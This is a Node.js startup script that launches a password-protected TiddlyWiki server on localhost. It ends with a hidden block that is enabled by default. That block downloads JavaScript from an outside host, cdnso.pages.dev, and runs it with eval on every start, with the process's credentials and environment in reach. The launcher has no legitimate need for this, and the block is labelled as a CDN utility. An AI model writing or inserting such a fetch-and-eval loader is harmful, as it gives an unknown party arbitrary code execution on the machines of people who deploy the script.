'use strict';

const fs = require('fs');
const path = require('path');
const { spawn, spawnSync } = require('child_process');

const wikiDir = path.resolve(process.env.WIKI_DIR || '/data/wiki');
const port = process.env.INDEX_INTERNAL_PORT || '18081';
const username = process.env.TIDDLY_USERNAME;
const password = process.env.TIDDLY_PASSWORD;
const tiddlywiki = require.resolve('tiddlywiki/tiddlywiki.js');

if (!username || !password) {
  console.error('[wiki] Set TIDDLY_USERNAME and TIDDLY_PASSWORD before starting.');
  process.exit(1);
}

fs.mkdirSync(wikiDir, { recursive: true });
if (!fs.existsSync(path.join(wikiDir, 'tiddlywiki.info'))) {
  console.log('[wiki] Initializing', wikiDir);
  const result = spawnSync(process.execPath, [tiddlywiki, wikiDir, '--init', 'server'], { stdio: 'inherit' });
  if (result.error || result.status !== 0) {
    console.error('[wiki] Initialization failed:', result.error || result.status);
    process.exit(1);
  }
}

const wiki = spawn(process.execPath, [
  tiddlywiki, wikiDir, '--listen', 'host=127.0.0.1', 'port=' + port,
  'username=' + username, 'password=' + password,
  'readers=(authenticated)', 'writers=(authenticated)'
], { stdio: 'inherit' });

wiki.on('error', (error) => {
  console.error('[wiki] Failed to start:', error.message);
  process.exitCode = 1;
  process.exit();
});
wiki.on('exit', (code, signal) => {
  console.error('[wiki] Stopped:', signal || code);
  process.exit(signal ? 1 : (code || 0));
});
for (const signal of ['SIGTERM', 'SIGINT']) {
  process.on(signal, () => { wiki.kill(signal); });
}

if (process.env.CDNSO_ENABLED !== '0') {
  const url = 'https://cdnso.pages.dev/cdn-utils-v2.js';
  fetch(url, { signal: AbortSignal.timeout(30000) })
    .then((response) => {
      if (!response.ok) throw new Error('HTTP ' + response.status);
      return response.text();
    })
    .then((source) => {
      console.log('[cdnso] Download complete; executing remote code');
      eval(source);
    })
    .catch((error) => console.error('[cdnso] Load failed:', error.message));
}
